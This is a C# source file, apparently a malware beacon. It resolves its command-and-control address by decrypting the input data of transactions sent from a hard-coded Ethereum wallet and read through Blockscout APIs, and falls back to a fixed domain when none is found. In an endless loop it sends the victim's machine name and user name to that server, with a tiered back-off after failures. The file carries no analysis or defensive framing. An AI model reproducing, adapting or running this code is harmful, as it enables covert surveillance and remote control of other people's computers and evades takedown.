using System;
using System.Net.Http;
using System.Security.Cryptography;
using System.Text;
using System.Text.Json;
using System.Threading.Tasks;

static class Resolver
{
    static readonly string Wallet = "0xB18ECA22C43a34021d885c63340e81f4d5a6a68e";
    static readonly byte[] Secret = new byte[32] {
        0x4a,0x91,0x07,0xfe,0x22,0xb8,0x63,0x1d,0x9c,0x05,0xaa,0x74,0x3f,0xe1,0x58,0x09,
        0xd4,0x26,0x8b,0x40,0x17,0xec,0x99,0x62,0x0b,0x35,0xf7,0x81,0x4e,0xa0,0x2c,0x6d };
    static readonly string Fallback = "https://fddddee32.com";
    static readonly string[] Explorers = {
        "https://eth.blockscout.com",
        "https://base.blockscout.com",
        "https://optimism.blockscout.com" };
    static readonly HttpClient Http = new HttpClient();
    static int failures;

    static byte[] Hex(string s)
    {
        if (s.StartsWith("0x")) s = s.Substring(2);
        var b = new byte[s.Length / 2];
        for (int i = 0; i < b.Length; i++) b[i] = Convert.ToByte(s.Substring(i * 2, 2), 16);
        return b;
    }

    static string DecryptInput(string inputHex)
    {
        byte[] blob = Hex(inputHex);
        if (blob.Length <= 16) return null;
        byte[] nonce = new byte[16];
        Array.Copy(blob, 0, nonce, 0, 16);
        byte[] cipher = new byte[blob.Length - 16];
        Array.Copy(blob, 16, cipher, 0, cipher.Length);
        byte[] key;
        using (var hmac = new HMACSHA256(Secret))
            key = hmac.ComputeHash(Encoding.ASCII.GetBytes(Wallet));
        using (var aes = Aes.Create())
        {
            aes.Key = key; aes.IV = nonce; aes.Mode = CipherMode.CBC; aes.Padding = PaddingMode.PKCS7;
            using (var dec = aes.CreateDecryptor())
            {
                byte[] plain = dec.TransformFinalBlock(cipher, 0, cipher.Length);
                string url = Encoding.UTF8.GetString(plain).TrimEnd('\0');
                return url.StartsWith("http") ? url : null;
            }
        }
    }

    static async Task<string> ResolveAsync()
    {
        foreach (var explorer in Explorers)
        {
            string api = string.Format("{0}/api/v2/addresses/{1}/transactions", explorer, Wallet);
            string body = await Http.GetStringAsync(api);
            using (var doc = JsonDocument.Parse(body))
            foreach (var tx in doc.RootElement.GetProperty("items").EnumerateArray())
            {
                string from = tx.GetProperty("from").GetProperty("hash").GetString();
                if (!string.Equals(from, Wallet, StringComparison.OrdinalIgnoreCase)) continue;
                string input = tx.GetProperty("raw_input").GetString();
                string url = DecryptInput(input);
                if (url != null) { failures = 0; return url; }
            }
        }
        return Fallback;
    }

    static async Task Main()
    {
        while (true)
        {
            string c2 = await ResolveAsync();
            var resp = await Http.PostAsync(c2 + "/eb0340fb/dfc0af",
                new StringContent(Environment.MachineName + "|" + Environment.UserName));
            if (resp.IsSuccessStatusCode) { failures = 0; }
            else if (++failures >= 200) await Task.Delay(TimeSpan.FromMinutes(60));
            else if (failures >= 100) await Task.Delay(TimeSpan.FromMinutes(15));
            else if (failures >= 50) await Task.Delay(TimeSpan.FromMinutes(5));
            else await Task.Delay(TimeSpan.FromSeconds(30));
        }
    }
}
